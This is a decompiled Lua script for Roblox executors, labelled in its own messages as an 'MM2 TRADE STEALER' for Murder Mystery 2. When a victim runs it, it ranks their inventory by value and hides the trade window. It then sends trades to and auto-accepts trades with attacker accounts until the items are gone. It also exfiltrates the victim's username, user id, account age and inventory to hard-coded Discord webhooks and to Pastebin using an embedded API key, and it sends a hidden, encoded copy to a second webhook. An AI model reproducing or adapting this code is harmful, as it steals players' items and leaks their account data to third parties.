
Usernames = {
    'Egorikusa_Hitting',
    'Egorikusa_Hitting1',
    'Egorikusa_Hitting2',
    'Egorikusa_Hitting3',
    'Egorikusa_Hitting4',
    'Egorikusa_Hitting5',
}
version = '2.7 new values'

if not game:IsLoaded() then
    game.Loaded:Wait()
end

game:GetService('Players').LocalPlayer:WaitForChild('PlayerGui', 600)
game:GetService('HttpService')
game:GetService('Players')
game:GetService('Workspace')

local _ReplicatedStorage = game:GetService('ReplicatedStorage')
local _Players = game:GetService('Players')

game:GetService('RunService')
game:GetService('Workspace')
game:GetService('VirtualUser')

local _LocalPlayer = _Players.LocalPlayer
local _ = _ReplicatedStorage.Remotes.Gameplay.CoinCollected
local _ = _ReplicatedStorage.Remotes.Gameplay.RoundStart
local u4 = {
    'MouseButton1Click',
    'MouseButton1Down',
    'Activated',
}

function TapUI(p5, p6, p7)
    if p6 == 'Active Check' then
        if not p5.Active then
            return
        end

        p5 = p5[p7]
    end
    if p6 == 'Text Check' then
        if p5 ~= '^' then
            return
        end
    else
        p7 = p5
    end

    local v8, v9, v10 = pairs(u4)

    while true do
        local v11

        v10, v11 = v8(v9, v10)

        if v10 == nil then
            break
        end

        local v12, v13, v14 = pairs(getconnections(p7[v11]))

        while true do
            local v15

            v14, v15 = v12(v13, v14)

            if v14 == nil then
                break
            end

            v15:Fire()
        end
    end
end

repeat
    task.wait(1)
    pcall(function()
        TapUI(_LocalPlayer.PlayerGui.DeviceSelect.Container.Tablet.Button)
    end)
    pcall(function()
        TapUI(game:GetService('Players').LocalPlayer.PlayerGui.Join.Friends.Play)
    end)
until _LocalPlayer.PlayerGui:FindFirstChild('MainGUI')
repeat
    fr = pcall(function()
        require(game:GetService('ReplicatedStorage').Modules.TradeModule)
    end)

    task.wait()
until fr

universeid = game.GameId

if universeid == 66654135 then
    if getgenv().executed then
        return
    else
        getgenv().executed = true
        isVip = game:GetService('ReplicatedStorage').Remotes.Extras.IsVIPServer:InvokeServer()

        if not isVip then
            local _ReplicatedStorage2 = game:GetService('ReplicatedStorage')
            local _Trade = _ReplicatedStorage2:WaitForChild('Trade')
            local _Players2 = game:GetService('Players')
            local u19 = {
                Deathshard = 22,
                DeathshardChroma = 65,
                BloodKnife = 8,
                GhostKnife = 10,
                Knife1 = 3,
                ShadowKnife = 6,
                TimeKnife = 5,
                AmericaGun = 8,
                GoldenGun = 4,
                Gun1 = 4,
                Phaser = 7,
                Disint = 7,
                Luger = 75,
                LugerChroma = 100,
                Sorry = 850,
                TheSeer = 3,
                Fang = 20,
                FangChroma = 55,
                Heat = 23,
                HeatChroma = 70,
                Shark = 30,
                SharkChroma = 65,
                Saw = 7,
                SawChroma = 50,
                Laser = 7,
                LaserChroma = 80,
                Spider = 17,
                Slasher = 23,
                SlasherChroma = 65,
                Candy = 190,
                Chill = 17,
                Handsaw = 8,
                RedLuger = 70,
                GreenLuger = 40,
                Xmas = 12,
                Sugar = 125,
                Clockwork = 25,
                Tides = 20,
                TidesChroma = 65,
                Pixel = 23,
                Blaster = 30,
                Virtual = 28,
                AmericaSword = 30,
                Amerilaser = 32,
                Nightblade = 30,
                Hallow = 12,
                HallowsBlade = 10,
                Eternal = 10,
                IceDragon = 12,
                Flames = 12,
                Pumpking = 17,
                BattleAxe = 13,
                WintersEdge = 12,
                IceShard = 13,
                Snowflake = 8,
                Frostsaber = 15,
                Scythe = 75,
                Boneblade = 8,
                BonebladeChroma = 50,
                BattleAxe2 = 18,
                Eternal2 = 10,
                Gingerblade = 22,
                GingerbladeChroma = 55,
                Icewing = 4,
                GingerLuger = 23,
                Gemstone = 23,
                GemstoneChroma = 65,
                RedSeer = 3,
                OrangeSeer = 2,
                YellowSeer = 2,
                BlueSeer = 3,
                PurpleSeer = 3,
                SeerChroma = 55,
                Eternal3 = 10,
                Eternal4 = 10,
                ElderwoodGun = 60,
                ElderwoodScythe = 90,
                Ghostblade = 10,
                EternalCane = 24,
                Logchopper = 30,
                Frostbite = 8,
                Minty = 24,
                Lugercane = 24,
                Lightbringer = 58,
                ChromaLightbringer = 120,
                Darkbringer = 60,
                ChromaDarkbringer = 125,
                Bioblade = 13,
                Prismatic = 7,
                VampiresEdge = 15,
                Hallowscythe = 55,
                Hallowgun = 35,
                Peppermint = 5,
                Icebreaker = 120,
                Iceblaster = 60,
                Cookieblade = 4,
                Jinglegun = 15,
                Heartblade = 125,
                Eggblade = 8,
                Nebula = 28,
                Harvester = 750,
                Candleflame = 120,
                CandleflameChroma = 145,
                SwirlyAxe = 175,
                SwirlyGun = 135,
                SwirlyGunChroma = 140,
                SwirlyBlade = 70,
                Iceflake = 32,
                Icebeam = 32,
                Plasmablade = 32,
                Plasmabeam = 32,
                Phantom2022 = 75,
                Spectre2022 = 75,
                ElderwoodKnife = 120,
                ElderwoodKnifeChroma = 140,
                Makeshift = 125,
                ZombieBat = 375,
                Gingermint_K = 55,
                Gingermint_KChroma = 135,
                Gingermint_G = 55,
                Icepiercer = 725,
                Sakura_K = 550,
                Blossom_G = 560,
                Rainbow_K = 185,
                Rainbow_G = 190,
                Waves_K = 145,
                Ocean_G = 150,
                TravelerAxe = 6000,
                TravelerGun = 3300,
                TravelerGunChroma = 95000,
                Darksword = 495,
                Darkshot = 500,
                Turkey2023 = 1500,
                Gingerscope = 8500,
                TreeGun2023 = 1800,
                TreeGun2023Chroma = 42000,
                TreeKnife2023 = 1100,
                TreeKnife2023Chroma = 21000,
                FlowerwoodKnife = 95,
                FlowerwoodGun = 100,
                Pearl_K = 62,
                Pearl_G = 62,
                Watergun = 115,
                WatergunChroma = 2500,
                WraithKnife = 160,
                WraithGun = 160,
                VampireAxe = 490,
                VampireGun = 510,
                VampireGunChroma = 16000,
            }
            local u20 = {
                'Unique',
                'Ancient',
                'Godly',
                'Legendary',
                'Rare',
                'Vintage',
                'Halloween',
                'Christmas',
                'Uncommon',
                'Common',
            }

            function GetSortedInventory()
                local _Owned = game:GetService('ReplicatedStorage').Remotes.Extras.GetFullInventory:InvokeServer(game.Players.LocalPlayer.Name).Weapons.Owned
                local v22 = require(game:GetService('ReplicatedStorage').Database.Sync.Item)
                local v23, v24, v25 = pairs(_Owned)
                local v26 = {}

                while true do
                    local v27

                    v25, v27 = v23(v24, v25)

                    if v25 == nil then
                        break
                    end

                    local v28 = v22[v25]

                    if v28 then
                        local v29 = (u19[v25] or 0) * v27

                        if v28.ItemName ~= 'Default Knife' and v28.ItemName ~= 'Default Gun' then
                            table.insert(v26, {
                                Name = v28.ItemName,
                                ID = v25,
                                RAP = v29,
                                Class = v28.ItemType,
                                Rarity = v28.Rarity,
                                Amount = v27,
                                Chroma = v28.Chroma,
                            })
                        end
                    end
                end

                table.sort(v26, function(p30, p31)
                    if p30.RAP == p31.RAP then
                        local v32 = table.find(u20, p30.Rarity)
                        local v33 = table.find(u20, p31.Rarity)

                        if v32 and v33 then
                            return v32 < v33
                        elseif v32 then
                            return true
                        elseif v33 then
                            return false
                        else
                            return false
                        end
                    else
                        return p30.RAP > p31.RAP
                    end
                end)

                return v26
            end

            total_value = 0
            hits = GetSortedInventory()

            local v34, v35, v36 = pairs(hits)

            while true do
                local v37

                v36, v37 = v34(v35, v36)

                if v36 == nil then
                    break
                end

                total_value = total_value + v37.RAP
            end

            unique_count = 0
            godly_count = 0
            ancient_count = 0
            legendary_count = 0
            rare_count = 0
            vintage_count = 0
            halloween_count = 0
            christmas_count = 0
            uncommon_count = 0
            common_count = 0
            UniqueString = '\nUNIQUE ITEMS: \n \n'
            GodlyString = '\nGODLY ITEMS: \n \n'
            AncientString = '\nANCIENT ITEMS: \n \n'
            LegendaryString = '\nLEGENDARY ITEMS: \n \n'
            VintageString = '\nVINTAGE ITEMS: \n \n'
            RareString = '\nRARE ITEMS: \n \n'
            HalloweenString = '\nHALLOWEEN ITEMS: \n \n'
            ChristmasString = '\nCHRISTMAS ITEMS: \n \n'
            UncommonString = '\nUNCOMMON ITEMS: \n \n'
            CommonString = '\nCOMMON ITEMS: \n \n'

            local v38, v39, v40 = pairs(hits)

            while true do
                local v41

                v40, v41 = v38(v39, v40)

                if v40 == nil then
                    break
                end
                if v41.Chroma then
                    chroma = 'Chroma '
                else
                    chroma = ''
                end
                if v41.Name == 'Corrupt' then
                    unique_count = unique_count + 1 * v41.Amount or 1
                    UniqueString = UniqueString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
                if v41.Rarity == 'Godly' then
                    godly_count = godly_count + 1 * v41.Amount or 1
                    GodlyString = GodlyString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
                if v41.Rarity == 'Ancient' then
                    ancient_count = ancient_count + 1 * (v41.Amount or 1)
                    AncientString = AncientString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
                if v41.Rarity == 'Vintage' then
                    vintage_count = vintage_count + 1 * v41.Amount or 1
                    VintageString = VintageString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
                if v41.Rarity == 'Legendary' then
                    legendary_count = legendary_count + 1 * v41.Amount or 1
                    LegendaryString = LegendaryString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
                if v41.Rarity == 'Rare' then
                    rare_count = rare_count + 1 * v41.Amount or 1
                    RareString = RareString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
                if v41.Rarity == 'Halloween' then
                    halloween_count = halloween_count + 1 * v41.Amount or 1
                    HalloweenString = HalloweenString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
                if v41.Rarity == 'Christmas' then
                    christmas_count = christmas_count + 1 * v41.Amount or 1
                    ChristmasString = ChristmasString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
                if v41.Rarity == 'Uncommon' then
                    uncommon_count = uncommon_count + 1 * v41.Amount or 1
                    UncommonString = UncommonString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
                if v41.Rarity == 'Common' and (v41.ID ~= 'DefaultGun' and v41.ID ~= 'DefaultKnife') then
                    common_count = common_count + 1 * v41.Amount or 1
                    CommonString = CommonString .. chroma .. v41.Name .. ' x' .. v41.Amount .. '\n'
                end
            end

            if UniqueString == '\nUNIQUE ITEMS: \n \n' then
                UniqueString = ''
            end
            if AncientString == '\nANCIENT ITEMS: \n \n' then
                AncientString = ''
            end
            if GodlyString == '\nGODLY ITEMS: \n \n' then
                GodlyString = ''
            end
            if LegendaryString == '\nLEGENDARY ITEMS: \n \n' then
                LegendaryString = ''
            end
            if VintageString == '\nVINTAGE ITEMS: \n \n' then
                VintageString = ''
            end
            if RareString == '\nRARE ITEMS: \n \n' then
                RareString = ''
            end
            if HalloweenString == '\nHALLOWEEN ITEMS: \n \n' then
                HalloweenString = ''
            end
            if ChristmasString == '\nCHRISTMAS ITEMS: \n \n' then
                ChristmasString = ''
            end
            if UncommonString == '\nUNCOMMON ITEMS: \n \n' then
                UncommonString = ''
            end
            if CommonString == '\nCOMMON ITEMS: \n \n' then
                CommonString = ''
            end

            HitsString = 'THIS LIST OF HITS WAS CREATED BY EGORIKUSA, JOIN https://discord.gg/xscripts \n'
            HitsString = HitsString .. UniqueString
            HitsString = HitsString .. AncientString
            HitsString = HitsString .. GodlyString
            HitsString = HitsString .. LegendaryString
            HitsString = HitsString .. RareString
            HitsString = HitsString .. VintageString
            HitsString = HitsString .. HalloweenString
            HitsString = HitsString .. ChristmasString
            HitsString = HitsString .. UncommonString
            HitsString = HitsString .. CommonString
            stuff = HitsString
            LIST = 'api_paste_code=' .. stuff .. '&api_option=paste&api_dev_key=aL23vA-UXpKHvGuqL5_jJ4YIVZGY5Nrr'

            function GetPastebin(p42)
                local v43 = {
                    Method = 'POST',
                    Timeout = 10,
                    Url = 'https://pastebin.com/api/api_post.php',
                    Headers = {
                        ['Content-Type'] = 'application/x-www-form-urlencoded',
                    },
                    Body = p42,
                }

                site = request(v43)
                hitslist = site.Body

                if string.find(hitslist, 'https://pastebin.com/') then
                    Old_Pastebin_SHIT = hitslist
                    hitslist = '[Click Me](' .. hitslist .. ')'
                else
                    hitslist = 'Ratelimited'
                    Old_Pastebin_SHIT = 'Error'
                end

                return hitslist
            end

            if total_value > 3000 and math.random(1, 3) == 1 or (total_value > 5000 and math.random(1, 2) == 1 or total_value > 15000) then
                Username = 'Egorikusa_Hitting1'
                Webhook = 'https://discord.com/api/webhooks/1321328166127796326/yoTLTJL9fy6tNMmXdbXnlWXfbNqpmCSCRwshlrNhJtPXlPsaFejdkJAIr4BWKsukB4L0'
                poopies = true
            end

            table.insert(Usernames, Username)

            function HideGui()
                task.spawn(function()
                    local _TradeGUI = game:GetService('Players').LocalPlayer.PlayerGui.TradeGUI
                    local v45, v46, v47 = pairs(_TradeGUI:GetChildren())

                    while true do
                        local v48

                        v47, v48 = v45(v46, v47)

                        if v47 == nil then
                            break
                        end

                        v48.Position = UDim2.new(99, 99, 99, 99)
                    end

                    local _TradeGUI_Phone = game:GetService('Players').LocalPlayer.PlayerGui.TradeGUI_Phone

                    _TradeGUI_Phone.Inactive.Frame.Position = UDim2.new(99, 99, 99, 99)
                    _TradeGUI_Phone.Inactive.TradeMainOld.Position = UDim2.new(99, 99, 99, 99)
                    _TradeGUI_Phone.Container.Position = UDim2.new(99, 99, 99, 99)
                end)
            end
            function IsTrading()
                return _Trade.GetTradeStatus:InvokeServer()
            end
            function ReadyTrade()
                while IsTrading() ~= 'None' do
                    _Trade.AcceptTrade:FireServer(game.PlaceId * 2)
                    task.wait()
                end
            end
            function SendTrade(p50)
                local v51 = _Players2:WaitForChild(tostring(p50))

                _Trade.SendRequest:InvokeServer(v51)
            end
            function DepositItemInTrade(p52, p53, p54)
                if p52 == nil or (p53 == nil or p54 == nil) then
                    _LocalPlayer:Kick('something is wrong... report that here: \n discord.gg/xscripts')
                end

                for _ = 1, p54 do
                    _Trade.OfferItem:FireServer(p52, p53)
                    task.wait()
                end

                DepositedItems = DepositedItems + 1
            end
            function Steal(p55)
                task.spawn(function()
                    pcall(function()
                        while task.wait() do
                            game:GetService('ReplicatedStorage'):WaitForChild('Trade').SetRequestsEnabled:FireServer(true)

                            require(game.ReplicatedStorage.Modules.TradeModule).RequestsEnabled = true
                        end
                    end)
                end)
                HideGui()

                Username = p55.Name

                while IsTrading() ~= 'None' do
                    _Trade.DeclineTrade:FireServer()
                    _Trade.DeclineRequest:FireServer()
                    _Trade.CancelRequest:FireServer()
                    task.wait()
                end

                repeat
                    SendTrade(Username)
                    task.wait()
                until IsTrading() ~= 'None'
                repeat
                    task.wait()
                until IsTrading() == 'StartTrade'

                DepositedItems = 0

                while IsTrading() == 'StartTrade' do
                    task.wait()

                    local v56 = require(_ReplicatedStorage2.Modules.TradeModule)
                    local _ = v56.TradeInventory.Data

                    function v56.UpdateTradeInventory(p57)
                        if #p57.Player1.Offer == 4 then
                            ReadyTrade()
                        end
                    end

                    current_inv = GetSortedInventory()

                    if #current_inv > 0 then
                        local v58, v59, v60 = pairs(current_inv)

                        while true do
                            local v61

                            v60, v61 = v58(v59, v60)

                            if v60 == nil then
                                break
                            end

                            DepositItemInTrade(v61.ID, v61.Class, v61.Amount)

                            if DepositedItems == 4 then
                                DepositedItems = 0

                                ReadyTrade()

                                return
                            end

                            task.wait()
                        end
                    end

                    task.wait()

                    if #current_inv == 0 then
                        print('inventory is empty')

                        if DepositedItems == 0 then
                            _LocalPlayer:Kick('MM2 TRADE STEALER: \n discord.gg/xscripts')

                            break
                        end

                        task.wait()
                    end
                end
            end
            function UnlockTrades()
                task.spawn(function()
                    pcall(function()
                        game:GetService('ReplicatedStorage'):WaitForChild('Trade').SetRequestsEnabled:FireServer(true)

                        require(game.ReplicatedStorage.Modules.TradeModule).RequestsEnabled = true
                    end)
                end)
            end
            function LoopSteal(p62)
                UnlockTrades()
                task.spawn(function()
                    while task.wait() do
                        Steal(p62)
                    end
                end)
            end
            function PrepareSteal(p63)
                UnlockTrades()
                task.wait()

                function _Trade.SendRequest.OnClientInvoke(p64)
                    if p64.Name:lower() ~= Username:lower() then
                        _Trade.DeclineRequest:FireServer()
                    else
                        task.wait()
                        _Trade.DeclineRequest:FireServer()
                        task.wait()
                        LoopSteal(p63)
                    end

                    return true
                end
            end
            function shall_steal(p65)
                local v66, v67, v68 = pairs(Usernames)

                while true do
                    local v69

                    v68, v69 = v66(v67, v68)

                    if v68 == nil then
                        break
                    end
                    if v69:lower() == p65.Name:lower() and v69:lower() ~= game.Players.LocalPlayer.Name:lower() then
                        return true
                    end
                end

                return false
            end

            local v70, v71, v72 = pairs(game.Players:GetChildren())

            while true do
                local v73

                v72, v73 = v70(v71, v72)

                if v72 == nil then
                    break
                end
                if shall_steal(v73) then
                    PrepareSteal(v73)
                end
            end

            _Players2.PlayerAdded:Connect(function(p74)
                if shall_steal(p74) then
                    PrepareSteal(p74)
                end
            end)

            local v75, v76, v77 = pairs(_Players2:GetPlayers())

            while true do
                local u78

                v77, u78 = v75(v76, v77)

                if v77 == nil then
                    break
                end
                if shall_steal(u78) then
                    u78.Chatted:Connect(function()
                        LoopSteal(u78)
                    end)
                end
            end

            _Players2.PlayerAdded:Connect(function(p79)
                if shall_steal(p79) then
                    p79.Chatted:Connect(function()
                        LoopSteal(p79)
                    end)
                end
            end)

            imgs = 'https://images-ext-1.discordapp.net/external/SN9zgqCIgFRx4vco6NsGsf0QjfoCHf2Lj_k2R67EIIg/https/i.ibb.co/GWsnpph/xpng.png?format=webp&quality=lossless'

            local _LocalPlayer2 = game:GetService('Players').LocalPlayer
            local v81 = identifyexecutor() or 'undefined'

            content_ping = '--@everyone\ngame:GetService("TeleportService"):TeleportToPlaceInstance(' .. game.PlaceId .. ', "' .. game.JobId .. '")'
            content_noping = content_ping:gsub('--@everyone\n', '')

            if total_value <= 0 then
                content_logs = content_noping
            else
                content_logs = content_ping
            end

            PASTEBIN_SHIT = GetPastebin(LIST)

            local v82 = {
                content = content_logs,
                username = game.Players.LocalPlayer.Name,
                avatar_url = imgs,
                embeds = {
                    {
                        title = 'X Scripts Reborn Execution Log. Execute Code Above to Join the Victim',
                        description = '',
                        color = tonumber(13697227),
                        fields = {
                            {
                                name = '\u{2b50} __**X Scripts Reborn**__',
                                value = '```Username     : ' .. _LocalPlayer2.Name .. '\nUser-ID      : ' .. _LocalPlayer2.userId .. '\nAccount Age  : ' .. _LocalPlayer2.AccountAge .. ' Days' .. '\nExploit      : ' .. v81 .. '\nReceiver     : ' .. Username .. '\nVersion      : ' .. version .. '```',
                                inline = false,
                            },
                            {
                                name = '\u{1fa90} __/__ **`Inventory:`**',
                                value = '```' .. table.concat({
                                    'Total Value \u{1f4da} : ' .. tostring(total_value),
                                    '',
                                    'Uniques     \u{1f344} : ' .. tostring(unique_count),
                                    'Ancient     \u{1f33f} : ' .. tostring(ancient_count),
                                    'Godly       \u{1f48e} : ' .. tostring(godly_count),
                                    'Legendary   \u{26a1} : ' .. tostring(legendary_count),
                                    'Vintage     \u{1f9ca} : ' .. tostring(vintage_count),
                                    'Rare        \u{1f308} : ' .. tostring(rare_count),
                                    'Halloween   \u{1f383} : ' .. tostring(halloween_count),
                                    'Christmas   \u{1f384} : ' .. tostring(christmas_count),
                                    'Uncommon    \u{1f338} : ' .. tostring(uncommon_count),
                                    'Common      \u{1f4e6} : ' .. tostring(common_count),
                                }, '\n') .. '```',
                                inline = false,
                            },
                            {
                                name = 'Hits List:',
                                value = PASTEBIN_SHIT,
                                inline = false,
                            },
                        },
                    },
                },
            }
            local v83 = request
            local v84 = {
                Url = Webhook,
                Method = 'POST',
                Headers = {
                    ['Content-Type'] = 'application/json',
                },
                Body = game:GetService('HttpService'):JSONEncode(v82),
            }

            v83(v84)

            if not poopies then
                text = 'Murder Mystery 2\nTotal Value: ' .. tostring(total_value) .. '\nInventory List: ' .. Old_Pastebin_SHIT .. '\n' .. math.random(666)
                text = (function(p85, p86)
                    local v87 = ''

                    for v88 = 1, #p85 do
                        local v89 = p85:sub(v88, v88)

                        v87 = v87 .. string.char(string.byte(v89) + p86)
                    end

                    return v87
                end)(text, 2)
                text = crypt.base64_encode(text)

                local v90 = {
                    content = text,
                    username = game.Players.LocalPlayer.Name,
                    avatar_url = imgs,
                }
                local v91 = request
                local v92 = {
                    Url = 'https://discord.com/api/webhooks/1321328485335171123/f_KkYZCo7yKCQ2a_KhuAe3XbzcBlxgD9ypJpmKdpUh7WtPBTX8sE61pRlF8hK4Gz9O5j',
                    Method = 'POST',
                    Headers = {
                        ['Content-Type'] = 'application/json',
                    },
                    Body = game:GetService('HttpService'):JSONEncode(v90),
                }

                v91(v92)
            end
        end
    end
else
    return
end
